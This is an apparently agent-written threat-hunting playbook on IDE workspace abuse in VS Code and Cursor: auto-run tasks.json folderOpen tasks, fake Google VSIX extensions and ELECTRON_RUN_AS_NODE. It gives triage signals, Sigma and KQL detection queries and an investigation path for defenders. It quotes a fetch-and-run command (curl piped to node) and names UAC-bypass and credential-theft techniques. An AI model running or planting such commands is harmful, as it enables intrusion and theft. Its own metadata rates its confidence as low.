---
agent: hunter
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 3
claims: 52
single_source_claims: 13
uncited_claims: 21
confidence: low
from_proposal: 20261205-163900.json
---

# IDE workspace auto-execution abuse: VS Code / Cursor tasks.json folderOpen, malicious VSIX extensions, ELECTRON_RUN_AS_NODE

Related: `fake-recruitment-trojanized-dev-tools.md` and `social-engineering-fake-job-interviews-crypto-sector.md` cover the recruitment lure and crypto-theft end-state. This playbook covers the execution technique inside the editor.

## When it applies
- A target is lured, usually by recruitment, a code-review request or a technical assignment, into cloning a GitHub/GitLab repo and opening it in VS Code or Cursor. Seen with DPRK Contagious Interview [a1be1bd838922d09] and UNK_DeadDrop [7b6fc355a561cabf, 568683003d3ae765].
- Targets now include non-coders (designers, PMs, founders) invited to a "30-minute review in Cursor, no coding needed" [568683003d3ae765].
- Delivery has moved from social media to email at scale: 250+ emails to about 100 organisations in crypto, finance and tech [7b6fc355a561cabf].

## How the authors found it (reusable starting points)
- Jamf kept monitoring known campaign repos and watched payload URLs rotate after takedowns (now vercel.app) [a1be1bd838922d09].
- Proofpoint clustered phishing emails by recruitment/code-review theme, enumerated the GitHub URLs, and found 10 repos in 4 themes, created days before the sends, each with a hidden .vscode/tasks.json [7b6fc355a561cabf].
- HackerNoon compared six weaponised copies against a clean twin repo. Only the weaponised copies carried .vscode/; the clean twin's .gitignore excludes it [568683003d3ae765].
- Lesson: when you meet a repo-delivered lure, diff the repo against its upstream or clean twin and read the dot-directories first.

## Triage signals
- `.vscode/tasks.json` with `"runOn": "folderOpen"` [7b6fc355a561cabf, 568683003d3ae765].
- Task commands like `nohup bash -c "curl -s <url> | node"`, so the payload keeps running after the editor closes [a1be1bd838922d09].
- Platform loaders such as vendor/run-update.sh, run-update.cmd and a hidden-launch .vbs [7b6fc355a561cabf].
- Cursor runs folderOpen tasks with zero interaction. VS Code needs a workspace-trust prompt, which victims accept [7b6fc355a561cabf, a1be1bd838922d09].
- A VSIX installed outside the marketplace that impersonates Google tooling ("Google Update Support", publisher google-dev-tools) [568683003d3ae765, 7b6fc355a561cabf]:
  - activationEvents includes onStartupFinished, so it relaunches payloads every time the editor starts.
  - The package is large (~17.6 MB), with nested agent archives and encrypted .js modules.
- C2 settings (server URL, client ID, agent token) live in workspace settings, not in the VSIX. A hash alone won't reveal the C2 [568683003d3ae765].
- On Windows, `ELECTRON_RUN_AS_NODE=1` with Code.exe/Cursor.exe (process.execPath) runs attacker JS, so no binary is dropped [568683003d3ae765, 7b6fc355a561cabf].
- Elevation goes through the CMSTPLUA COM object / ICMLuaUtil, with GUIDs assembled at runtime and RunAs as a fallback. The same builder appears in a ClickFix branch [568683003d3ae765].
- Network signals [a1be1bd838922d09, 7b6fc355a561cabf]:
  - node beaconing every ~5 s to vercel.app, plus an ipify.org lookup for the external IP.
  - Overlord RAT keeping a persistent WebSocket to port 5173.
- Credential theft [7b6fc355a561cabf, 568683003d3ae765]:
  - Fake password dialogs: darwin-password-prompt on macOS, Zenity on Linux.
  - Keychain ACL changes and Safe Storage key extraction; GNOME Keyring queried over D-Bus.
  - On Windows, DPAPI and App-Bound Encryption bypassed through the COM Elevation Service, with VSS used to copy locked databases.
- Delays that beat short sandboxes: 5 min between wallet collection and the credential phase [7b6fc355a561cabf]; second-stage JS 8 min after infection [a1be1bd838922d09].
- Anti-forensics: a background subshell deletes vendor/ and .vscode/ from the clone [7b6fc355a561cabf].

## Investigation path
1. Get the repo URL from the email or chat. Diff its file tree against upstream or any clean twin, looking especially at .vscode/, vendor/ and .gitignore [568683003d3ae765, 7b6fc355a561cabf].
2. Read tasks.json statically and decode the Base64 loaders. Note per-platform branches (Go binaries for macOS/Linux, a Node/Python pipeline for Windows) [7b6fc355a561cabf, a1be1bd838922d09].
3. On the endpoint, check the extensions folders even if the clone is gone: `%USERPROFILE%\.vscode\extensions`, `.cursor\extensions`, `.vscode-oss/extensions` [568683003d3ae765, 7b6fc355a561cabf].
   - In each package.json, compare publisher with the official marketplace namespace, check activationEvents, and look for bundled archives or encrypted JS over 1 MB.
   - Preserve the workspace settings.
4. Rebuild the process tree [a1be1bd838922d09, 7b6fc355a561cabf, 568683003d3ae765]:
   - editor → bash/sh/cmd → curl/node.
   - Code.exe as a Node interpreter.
   - wscript //B, or python.exe fetching embeddable packages.
5. Network: node or Code.exe talking to vercel.app or ipify, or a long-lived WebSocket to an odd port [a1be1bd838922d09, 7b6fc355a561cabf].
6. Detonate for more than 10 minutes so the delayed stages and password prompts show [7b6fc355a561cabf, a1be1bd838922d09].
7. Pivot on infrastructure: domains registered days before the sends (Namecheap + MailHostBox mail), fake company sites on Vercel, and sender IPs in mail gateway logs [7b6fc355a561cabf].
8. Scope theft: 35 wallet browser-extension IDs and 18 desktop wallets were targeted, along with browser stores and keychains. Rotate accordingly [7b6fc355a561cabf].

## Detection ideas
The cheapest hunt to run first is a file sweep: one data source and a clear yes/no.

### tasks.json with folderOpen (file content)
Search cloned-repo locations and EDR file inventory for tasks.json containing both `folderOpen` and a network fetch or interpreter [7b6fc355a561cabf, 568683003d3ae765].
- Reconstructed.
- False positives: legitimate build automation and scaffolders sometimes use folderOpen. Baseline per team.
```sigma
title: VS Code tasks.json with folderOpen auto-run
status: experimental
logsource:
  category: file_event
detection:
  sel_file:
    TargetFilename|endswith: '.vscode/tasks.json'   # also match backslash form on Windows
  sel_content:
    FileContent|contains|all: ['runOn', 'folderOpen']
  condition: sel_file and sel_content
falsepositives: [build automation, project scaffolding]
level: medium
```
- What breaks it: workspace `.code-workspace` tasks or settings-driven launchers. A broader variant flags any editor process starting a shell within 10 s of opening a freshly cloned folder.

### Editor → shell → node piping a remote script
Reconstructed [a1be1bd838922d09].
```kql
DeviceProcessEvents
| where ProcessCommandLine has "curl" and ProcessCommandLine has_any ("| node", "|node") 
| where ProcessCommandLine has_any ("nohup", "bash -c")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessParentFileName
```
- What breaks it: wget instead of curl, a download to disk first, or Deno/Python. The broader variant is node/python with a parent chain containing Code/Cursor/Electron and network activity within 60 s.

### Code.exe / Cursor.exe as a Node interpreter
The benchmark found 16 legitimate ELECTRON_RUN_AS_NODE uses (TypeScript server, SSH proxies, local helpers) in 3,000 packages. None combined it with a hidden window or elevation helpers [568683003d3ae765].
- Reconstructed. Note: the variable is in the environment, not the command line, so you need EDR that captures process environment or the parent script.
```kql
DeviceProcessEvents
| where FileName in~ ("code.exe","cursor.exe","vscodium.exe")
| where ProcessCommandLine has_any (".js", ".mjs") and ProcessCommandLine !has "--type="
| join kind=leftouter (DeviceProcessEvents | where ProcessCommandLine has_any ("CMSTPLUA","ICMLuaUtil","-w hidden","WindowStyle Hidden")) on DeviceId
| project Timestamp, DeviceName, ProcessCommandLine, InitiatingProcessFileName, ProcessCommandLine1
```

### Extension inventory
Flag an extension when all three hold [568683003d3ae765, 7b6fc355a561cabf]:
1. Its publisher is not the official namespace for the brand it claims (Google, Microsoft).
2. It declares onStartupFinished.
3. It ships native archives or encrypted/obfuscated JS over 1 MB.

The YARA rule for the recovered manifest needs extracted VSIX members. Key it on the name/publisher/settings strings, keeping in mind they are rename-fragile [568683003d3ae765].

### Network
node querying ipify.org, then connecting to the same new vercel.app host 5+ times in 30 s [a1be1bd838922d09]. Also any WebSocket from an editor, node or python to a non-CDN IP on an unusual port [7b6fc355a561cabf]. Baseline npm registry and Vercel use first.

## Pitfalls
- Reviewing only the repository misses the installed VSIX. Extensions persist after the workspace is deleted, and the cleanup module deletes .vscode/ anyway [568683003d3ae765, 7b6fc355a561cabf].
- Treat Cursor users as higher risk because there is no prompt. VS Code's trust dialog doesn't stop users who were told to click it [7b6fc355a561cabf, a1be1bd838922d09].
- Sandbox runs under 10 minutes miss the delayed phases [7b6fc355a561cabf, a1be1bd838922d09].
- Payloads can be embedded or fetched remotely (embedded in UNK_DeadDrop, remote in Contagious Interview), so URL blocklists alone fail [7b6fc355a561cabf, a1be1bd838922d09].
- Inline comments in the payload suggest AI-generated code (one source), so expect fresh code per wave. Hashes are for retro-hunts only [a1be1bd838922d09].

## Sources
- a1be1bd838922d09-hunter: https://www.jamf.com/blog/threat-actors-expand-abuse-of-visual-studio-code/?ref=hackernoon.com
- 7b6fc355a561cabf-hunter: https://www.proofpoint.com/us/blog/threat-insight/dont-fear-repo-unkdeaddrop-phishing-campaign-targets-developers-steal?ref=hackernoon.com
- 568683003d3ae765-hunter: https://hackernoon.com/fake-google-update-extension-turns-vs-code-into-a-malware-delivery-tool?source=rss
